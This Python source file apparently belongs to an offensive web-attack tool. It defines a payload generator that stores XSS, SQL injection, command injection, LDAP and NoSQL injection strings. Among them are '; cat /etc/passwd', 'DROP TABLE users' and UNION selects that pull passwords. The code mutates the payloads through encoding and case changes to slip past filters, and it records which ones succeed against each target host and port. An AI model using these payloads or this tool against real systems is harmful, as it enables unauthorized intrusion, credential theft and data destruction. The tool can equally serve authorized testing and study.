"""
AI Payload Generator - Intelligent payload creation and optimization
"""

import random
import string
from typing import Dict, List, Any, Optional
import logging

logger = logging.getLogger(__name__)

class PayloadGenerator:
    """AI-powered payload generation and optimization"""
    
    def __init__(self):
        self.payload_library = self._initialize_payload_library()
        self.success_rates = {}
        self.learning_data = {}
    
    def _initialize_payload_library(self) -> Dict[str, List[str]]:
        """Initialize comprehensive payload library"""
        return {
            'XSS': [
                '<script>alert("XSS")</script>',
                '<img src=x onerror=alert("XSS")>',
                '<svg onload=alert("XSS")>',
                'javascript:alert("XSS")',
                '<iframe src="javascript:alert(\'XSS\')"></iframe>',
                '<body onload=alert("XSS")>',
                '<input onfocus=alert("XSS") autofocus>',
                '<select onfocus=alert("XSS") autofocus>',
                '<textarea onfocus=alert("XSS") autofocus>',
                '<keygen onfocus=alert("XSS") autofocus>',
                '<video><source onerror="alert(\'XSS\')">',
                '<audio src=x onerror=alert("XSS")>',
                '<details open ontoggle=alert("XSS")>',
                '<marquee onstart=alert("XSS")>',
                '<div onmouseover=alert("XSS")>Hover me</div>'
            ],
            'SQL Injection': [
                "' OR '1'='1",
                "' UNION SELECT NULL--",
                "admin'--",
                "' OR 1=1#",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' UNION SELECT user(),database(),version()--",
                "' OR 'x'='x",
                "admin' OR '1'='1'--",
                "' OR '1'='1' /*",
                "'; DROP TABLE users; --",
                "' UNION SELECT password FROM users--",
                "' OR 1=1 LIMIT 1--",
                "admin'/**/OR/**/1=1#",
                "' OR '1'='1' AND '1'='1",
                "' UNION ALL SELECT NULL,username,password FROM users--"
            ],
            'Command Injection': [
                "; ls -la",
                "| whoami",
                "` id `",
                "$(id)",
                "; cat /etc/passwd",
                "| cat /etc/hosts",
                "; uname -a",
                "` whoami `",
                "$(whoami)",
                "; ps aux",
                "| netstat -an",
                "; ifconfig",
                "` pwd `",
                "$(pwd)",
                "; find / -name '*.txt' 2>/dev/null"
            ],
            'LDAP Injection': [
                "*)(uid=*))(|(uid=*",
                "*)(|(password=*))",
                "admin)(&(password=*))",
                "*)(|(objectClass=*))",
                "admin)(|(objectClass=user))",
                "*)(|(cn=*))",
                "admin)(&(objectClass=person))",
                "*)(|(mail=*))",
                "admin)(|(sn=*))",
                "*)(|(givenName=*))"
            ],
            'NoSQL Injection': [
                "' || '1'=='1",
                "'; return true; //",
                "1'; return true; //",
                "admin' || '1'=='1",
                "' || this.password.match(/.*/) || '",
                "'; return this.password; //",
                "1'; return this.username; //",
                "' || this.username.match(/.*/) || '",
                "'; return this.role; //",
                "1'; return this.email; //"
            ]
        }
    
    def generate_payloads(self, attack_type: str, target_info: Dict[str, Any], count: int = 10) -> List[str]:
        """Generate optimized payloads for attack type"""
        try:
            base_payloads = self.payload_library.get(attack_type, [])
            if not base_payloads:
                return []
            
            # Get successful payloads for this target
            target_key = f"{target_info.get('host', 'unknown')}:{target_info.get('port', 80)}"
            successful_payloads = self.success_rates.get(target_key, {}).get(attack_type, [])
            
            # Combine base and successful payloads
            all_payloads = base_payloads + successful_payloads
            
            # Remove duplicates and select best ones
            unique_payloads = list(dict.fromkeys(all_payloads))
            
            # Select top payloads based on success rate
            selected_payloads = self._select_best_payloads(unique_payloads, attack_type, count)
            
            # Generate variations
            variations = self._generate_variations(selected_payloads, attack_type)
            
            return variations[:count]
            
        except Exception as e:
            logger.error(f"Error generating payloads: {e}")
            return []
    
    def _select_best_payloads(self, payloads: List[str], attack_type: str, count: int) -> List[str]:
        """Select best payloads based on success rate"""
        if len(payloads) <= count:
            return payloads
        
        # Sort by success rate (if available)
        payload_scores = []
        for payload in payloads:
            score = self._calculate_payload_score(payload, attack_type)
            payload_scores.append((payload, score))
        
        # Sort by score and return top count
        payload_scores.sort(key=lambda x: x[1], reverse=True)
        return [payload for payload, score in payload_scores[:count]]
    
    def _calculate_payload_score(self, payload: str, attack_type: str) -> float:
        """Calculate payload effectiveness score"""
        score = 0.0
        
        # Length factor (moderate length is better)
        length = len(payload)
        if 10 <= length <= 100:
            score += 0.3
        elif length > 100:
            score += 0.1
        
        # Complexity factor
        special_chars = sum(1 for c in payload if c in '<>{}[]()"\'\\')
        score += min(special_chars * 0.1, 0.3)
        
        # Attack-specific factors
        if attack_type == 'XSS':
            if '<script' in payload.lower():
                score += 0.2
            if 'onerror' in payload.lower():
                score += 0.2
            if 'onload' in payload.lower():
                score += 0.2
        
        elif attack_type == 'SQL Injection':
            if 'UNION' in payload.upper():
                score += 0.2
            if 'SELECT' in payload.upper():
                score += 0.2
            if '--' in payload:
                score += 0.1
        
        return min(score, 1.0)
    
    def _generate_variations(self, payloads: List[str], attack_type: str) -> List[str]:
        """Generate variations of payloads"""
        variations = []
        
        for payload in payloads:
            variations.append(payload)  # Original
            
            # Encoding variations
            variations.extend(self._generate_encoding_variations(payload))
            
            # Case variations
            variations.extend(self._generate_case_variations(payload))
            
            # Parameter variations
            variations.extend(self._generate_parameter_variations(payload, attack_type))
        
        return list(dict.fromkeys(variations))  # Remove duplicates
    
    def _generate_encoding_variations(self, payload: str) -> List[str]:
        """Generate encoding variations"""
        variations = []
        
        # URL encoding
        url_encoded = payload.replace(' ', '%20').replace('<', '%3C').replace('>', '%3E')
        variations.append(url_encoded)
        
        # HTML encoding
        html_encoded = payload.replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;')
        variations.append(html_encoded)
        
        # Unicode encoding
        unicode_encoded = ''.join(f'\\u{ord(c):04x}' for c in payload)
        variations.append(unicode_encoded)
        
        return variations
    
    def _generate_case_variations(self, payload: str) -> List[str]:
        """Generate case variations"""
        variations = []
        
        # Uppercase
        variations.append(payload.upper())
        
        # Lowercase
        variations.append(payload.lower())
        
        # Mixed case
        mixed = ''.join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(payload))
        variations.append(mixed)
        
        return variations
    
    def _generate_parameter_variations(self, payload: str, attack_type: str) -> List[str]:
        """Generate parameter variations"""
        variations = []
        
        if attack_type == 'XSS':
            # Different event handlers
            event_handlers = ['onclick', 'onmouseover', 'onfocus', 'onblur', 'onchange']
            for handler in event_handlers:
                if 'on' in payload.lower():
                    new_payload = payload.replace('onerror', handler).replace('onload', handler)
                    variations.append(new_payload)
        
        elif attack_type == 'SQL Injection':
            # Different comment styles
            comment_styles = ['--', '#', '/*', '*/']
            for comment in comment_styles:
                if '--' in payload:
                    new_payload = payload.replace('--', comment)
                    variations.append(new_payload)
        
        return variations
    
    def learn_from_success(self, attack_type: str, target_info: Dict[str, Any], successful_payloads: List[str]):
        """Learn from successful payloads"""
        try:
            target_key = f"{target_info.get('host', 'unknown')}:{target_info.get('port', 80)}"
            
            if target_key not in self.success_rates:
                self.success_rates[target_key] = {}
            
            if attack_type not in self.success_rates[target_key]:
                self.success_rates[target_key][attack_type] = []
            
            # Add successful payloads
            self.success_rates[target_key][attack_type].extend(successful_payloads)
            
            # Keep only recent successful payloads (last 100)
            self.success_rates[target_key][attack_type] = self.success_rates[target_key][attack_type][-100:]
            
        except Exception as e:
            logger.error(f"Error learning from success: {e}")
    
    def get_payload_statistics(self) -> Dict[str, Any]:
        """Get payload generation statistics"""
        total_targets = len(self.success_rates)
        total_payloads = sum(len(payloads) for target_payloads in self.success_rates.values() 
                           for payloads in target_payloads.values())
        
        return {
            'total_targets': total_targets,
            'total_successful_payloads': total_payloads,
            'attack_types': list(self.payload_library.keys()),
            'success_rates': self.success_rates
        }
